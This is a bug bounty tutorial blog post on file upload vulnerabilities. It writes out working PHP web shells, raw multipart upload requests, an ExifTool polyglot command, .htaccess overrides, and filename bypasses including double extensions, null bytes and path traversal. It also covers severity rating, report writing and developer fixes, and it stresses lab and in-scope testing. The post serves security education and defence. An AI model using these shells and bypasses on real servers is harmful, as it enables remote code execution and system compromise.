# File Upload Vulnerabilities

- **Source URL:** https://hackersatty.medium.com/file-upload-vulnerabilities-how-i-find-and-report-them-for-bug-bounties-d3477b820a98
- **Fetched from:** https://hackersatty.medium.com/feed
- **Fetched:** 2026-12-24
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15058 (id 15058)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
About Me

I’m hackersatty, a security analyst and bug bounty hunter on HackerOne. I spend my days breaking web apps the legal way and writing up what I learn so beginners can skip the months of confusion I went through. This one is all about file uploads — one of the most beginner-friendly paths to a serious, high-impact finding.

### What a File Upload Vulnerability Actually Is

Almost every app lets you upload something — a profile picture, a resume, a support attachment, an invoice. A file upload vulnerability happens when the server accepts those files without properly validating their name, type, contents, or size. That definition comes straight from PortSwigger’s Web Security Academy, and it’s worth memorizing because each of those four words is a place where testing pays off.

Here’s why it matters so much. If the server lets you upload a file and lets you execute it, you can upload server-side code — a web shell — and run commands on the box. That’s Remote Code Execution (RCE), usually the highest-severity bug a program can receive. Even when full RCE isn’t on the table, a sloppy upload feature can still leak files, store malicious scripts that run in other users’ browsers, or overwrite things it shouldn’t.

In short: uploads sit right on the boundary between “data” and “code,” and that boundary is exactly where bugs live.

### How It Works Under the Hood

When you upload a file, your browser sends a multipart/form-data request. Each part has its own headers, and the one testers care about most is the per-part Content-Type. Here’s a trimmed-down example of what hits the server when you upload an avatar:

POST /my-account/avatar HTTP/1.1

Host: your-lab.example

Content-Type: multipart/form-data; boundary=----Boundary123

Content-Length: 412

------Boundary123

Content-Disposition: form-data; name="avatar"; filename="cat.jpg"

Content-Type: image/jpeg

\<raw bytes of the image go here>

------Boundary123

Content-Disposition: form-data; name="submit"

Content-Type: text/plain

Upload

------Boundary123--

The server reads that filename, decides where to save the file, and often decides whether it’s allowed based on the extension or that Content-Type header. If it then stores the file somewhere web-accessible and the server is willing to execute that file type, you have a problem.

The classic proof is a tiny PHP web shell. A web shell is just a malicious script that runs commands when you request it over HTTP. The simplest one reads a file:

\<?php echo file\_get\_contents(‘/home/carlos/secret’); ?>

A more flexible version runs whatever command you pass in the URL:

\<?php echo system($\_GET\[‘cmd’\]); ?>

If you upload that as shell.php, and then visit [https://your-lab.example/files/avatars/shell.php?cmd=id,](https://your-lab.example/files/avatars/shell.php?cmd=id,) a vulnerable server runs id and echoes the result back. That response is your RCE.

### Where to Find It

You find upload bugs by first finding upload features, then probing how each one validates. Recon tips I actually use:

Hunt every upload point. Profile/avatar images, document attachments, resume uploads, CSV/XLSX importers, “import from URL” fields, rich-text editors (TinyMCE, CKEditor), ticket/chat attachments, and bulk-import tools.

Watch the response. Does the app tell you where the file landed? Look for a returned URL, an image src, or a download link — that path is where you’ll test for execution.

Note the tech stack. The executable extension you aim for depends on the server. PHP targets want .php; a Windows/IIS app wants .asp or .aspx; Java apps want .jsp.

Tools that make this efficient:

Burp Suite — Proxy and Repeater. Proxy captures the upload request; Repeater lets you resend it while tweaking the filename, Content-Type, and body. This is where 90% of upload testing happens.

Burp Intruder. Load a list of alternate extensions (.phtml, .php5, .pht) and fuzz the filename to see which ones the server accepts.

ExifTool — a command-line tool for embedding payloads into real image metadata, used to build polyglot files:

exiftool -Comment="\<?php echo system($\_GET\['cmd'\]); ?>" cat.jpg -o polyglot.php

A wordlist of extensions. PayloadsAllTheThings keeps a well-maintained “Upload Insecure Files” section; understand the entries rather than blindly firing them.

### Step-by-Step Testing

Do all of this against a target you’re allowed to test — a PortSwigger lab, your own app, or an in-scope program. Here’s my repeatable method.

#### Step 1 — Upload a normal file and map the flow

Upload a genuine image first. Capture the request in Burp and find where the file ends up.

POST /my-account/avatar HTTP/1.1

Host: your-lab.example

Content-Type: multipart/form-data; boundary=----b

------b

Content-Disposition: form-data; name="avatar"; filename="cat.jpg"

Content-Type: image/jpeg

\<image bytes>

------b--

Look for: a 200 or 302, plus a path in the response like /files/avatars/cat.jpg. Request that path — if your image loads, you now know the upload directory.

#### Step 2 — Try the naive case: upload a plain web shell

Send the request to Repeater, rename the file to shell.php, and swap the body for your PHP one-liner.

POST /my-account/avatar HTTP/1.1

Host: your-lab.example

Content-Type: multipart/form-data; boundary=----b

------b

Content-Disposition: form-data; name="avatar"; filename="shell.php"

Content-Type: application/x-httpd-php

\<?php echo file\_get\_contents('/home/carlos/secret'); ?>

------b--

Look for: a successful upload. Then fetch the file:

curl [https://your-lab.example/files/avatars/shell.php](https://your-lab.example/files/avatars/shell.php)

If the secret prints, you have RCE on an unvalidated upload. That’s the exact scenario in PortSwigger’s lab “Remote code execution via web shell upload.”

#### Step 3 — If it’s blocked, test the Content-Type check

Many servers reject anything whose part Content-Type isn’t an image. Keep the .php filename but lie about the type:

Content-Disposition: form-data; name="avatar"; filename="shell.php"

Content-Type: image/jpeg

\<?php echo system($\_GET\['cmd'\]); ?>

Look for: the upload now succeeding. If it does, the server trusted a header you fully control. This is PortSwigger’s “Web shell upload via Content-Type restriction bypass.”

#### Step 4 — If the extension is blocked, attack the blocklist

Blocklists are leaky. Try alternate executable extensions the server still runs:

shell.phtml

shell.php5

shell.pht

Look for: any variant that both uploads and executes. That’s “Web shell upload via extension blacklist bypass.”

### Variants and Bypasses

This is where beginners either give up too early or get creative and win. When a filter blocks you, it’s rejecting a pattern — your job is to satisfy the app’s check while still landing a file the server will execute.

#### Obfuscated extensions

Mixed case: shell.pHp (beats case-sensitive blocklists).

Double extension: shell.php.jpg or shell.jpg.php, depending on how the parser reads it.

Trailing junk: a trailing dot or space — shell.php. or shell.php with a trailing %20.

URL encoding: shell%2Ephp (%2E decodes to a dot).

Semicolon / null byte tricks: shell.asp;.jpg or, on old stacks, shell.php%00.jpg.

Non-recursive stripping: if the filter strips the .php substring only once, feed it shell.p.phphp. Removing the inner .php collapses it back to shell.php — a live extension the filter thought it had cleaned. PortSwigger covers obfuscation tricks like this in “Web shell upload via obfuscated file extension.”

#### Overriding the server config

If you can upload a .htaccess file (Apache) or web.config (IIS) into the directory, you can teach the server to execute a new extension. For example, an .htaccess containing:

AddType application/x-httpd-php .l33t

now makes the server run shell.l33t as PHP. Upload the .htaccess, then upload your shell with the custom extension.

#### Beating content inspection with polyglots

Some servers check magic bytes — a real JPEG starts with FF D8 FF. A polyglot file is a valid image and valid code. Build one with ExifTool (shown earlier) so the file passes the image check but still contains your PHP. That’s PortSwigger’s “Remote code execution via polyglot web shell upload.”

#### Path traversal in the filename

Servers often use the filename to decide where to save. If the upload dir blocks execution but another dir doesn’t, traverse out of it:

Content-Disposition: form-data; name=”avatar”; filename=”../shell.php”

If that’s filtered, URL-encode the slash: ..%2fshell.php. This is “Web shell upload via path traversal.” In a publicly documented write-up, a tester changed exploit.php to ../exploit.php, the upload was accepted into a parent directory, and requesting it there executed the code (InfoSec Write-ups, “Web Shell Upload via Path Traversal”).

### Proof of Concept (Safe and Legal)

Use the PortSwigger lab “Remote code execution via web shell upload” — it’s free, deliberately vulnerable, and the ideal place to build your first clean PoC. The flow:

1. Log in and go to the avatar upload on My account.
2. 2\. Create shell.php with \<?php echo file\_get\_contents(‘/home/carlos/secret’); ?>.
3. 3\. Upload it and note the returned path, e.g. /files/avatars/shell.php.
4. 4\. Fetch it: curl [https://YOUR-LAB-ID.web-security-academy.net/files/avatars/shell.php](https://YOUR-LAB-ID.web-security-academy.net/files/avatars/shell.php)
5. 5\. Copy the secret, submit it, lab solved.

For a real program, your PoC should prove impact with the least intrusive action — read a harmless marker file or run id, screenshot it, and stop. Never run destructive commands, never pivot, never touch other users’ data.

### Severity and Impact

Rate honestly. The whole range lives here, and inflating severity burns your reputation.

Critical / High — code execution. If you can upload and execute a shell, that’s RCE. In CVSS terms you’re looking at Confidentiality, Integrity and Availability all High, often with a network attack vector — a 9.0+ score. This is as serious as web bugs get.

Medium — stored XSS via upload. Uploading an .svg or .html that runs JavaScript when viewed hits other users, not the server. Real, but not RCE.

Low / Medium — file read or SSRF. An “upload from URL” feature that fetches internal addresses can become SSRF; some parsers leak local files.

Informative — no execution, no impact. If you can upload a .php but the server serves it as plain text and nothing runs it, that’s a weakness, not an exploit. Say so. The execution step is what turns “unrestricted upload” into a payout.

The deciding question is always: does the uploaded file actually execute or reach a victim? If you can’t show that, you don’t have a high.

### Real-World Context

File upload RCE is not theoretical — it’s one of the most reliably paid bug classes, and plenty of reports are public.

Semrush — RCE via logo upload. A publicly disclosed HackerOne report describes remote code execution achieved through the logo/report upload on semrush.com. It’s one of the most-upvoted upload reports in the community archive of disclosed HackerOne reports (reddelexc/hackerone-reports).

Starbucks — web shell via file upload. Another disclosed HackerOne report documents a web shell uploaded to ecjobs.starbucks.com.cn, again catalogued in that same public archive.

I’m citing the upvote-ranked public archive rather than quoting bounty figures, because the disclosed entries don’t reliably list the amounts — and I’d rather tell you what’s verifiable than invent a number.

### Writing the Report

A clear report gets triaged faster and paid better. Here’s the template I use:

Title: Unrestricted file upload leads to RCE via web shell on \[endpoint\]

Summary: The avatar upload at /my-account/avatar accepts PHP files and stores them in a web-accessible, executable directory, allowing remote code execution.

Steps to Reproduce:

1. Log in and go to My Account.
2. 2\. Upload a file named shell.php containing a PHP web shell (PoC below).
3. 3\. Observe the stored path returned: /files/avatars/shell.php
4. 4\. Request GET /files/avatars/shell.php?cmd=id
5. 5\. The response contains command output, confirming RCE.

Impact: Full remote code execution as the web server user, enabling access to server files and potential compromise of the host.

Suggested Fix: Validate extensions against an allowlist, rename files server-side, store uploads outside the webroot, and disable execution in the upload directory.

Attach request/response screenshots and keep the PoC harmless.

### How Developers Fix It

Share these in your report — it shows maturity and helps the fix land. OWASP’s File Upload Cheat Sheet frames all of this as defense in depth, where no single control is enough on its own.

Allowlist extensions, never blocklist, and validate after decoding the filename.

Rename files server-side to something you generate, like a UUID — this kills extension and traversal tricks at once.

Store uploads outside the webroot (or on a separate host), and serve them by mapping an ID to the file rather than exposing the raw path.

Disable execution and config overrides (.htaccess, web.config) in the upload directory.

Re-encode images and strip metadata; verify signatures with content-type, never alone.

Enforce size limits and require authentication on the endpoint.

A minimal safe handler looks like this:

import uuid, os

ALLOWED = {"jpg", "png", "gif"}

UPLOAD\_DIR = "/var/app/uploads" # outside the webroot

def save\_upload(file):

ext = file.filename.rsplit(".", 1)\[-1\].lower()

if ext not in ALLOWED:

raise ValueError("File type not allowed")

safe\_name = f"{uuid.uuid4()}.{ext}" # server-generated name

file.save(os.path.join(UPLOAD\_DIR, safe\_name))

return safe\_name

The key moves: an allowlist, a server-generated name, and a storage path the server won’t execute.

### Quick Checklist

Find every upload feature, including “import from URL” and rich-text editors.

Upload a clean file first and locate where it’s stored.

Try a plain .php (or .asp/.jsp) web shell before anything fancy.

If blocked, spoof the part Content-Type to image/jpeg.

Fuzz alternate extensions: .phtml, .php5, .pht.

Try obfuscation: mixed case, double extensions, trailing dots, URL/null-byte tricks.

Attempt .htaccess/web.config overrides and image polyglots.

Test path traversal in the filename (../shell.php, ..%2fshell.php).

Prove execution with a harmless command, then stop.

Rate severity by whether the file truly executes or reaches a victim.

### Final Thoughts

File uploads reward patience: find the feature, learn exactly what the filter checks, and satisfy that check while still landing executable code. Only ever test your own apps, labs, or programs you’re explicitly in scope for — an out-of-scope upload isn’t a finding, it’s a crime. Stay in scope, prove impact cleanly, and write it up so the fix is obvious.

Keep Hunting, Keep Learning!
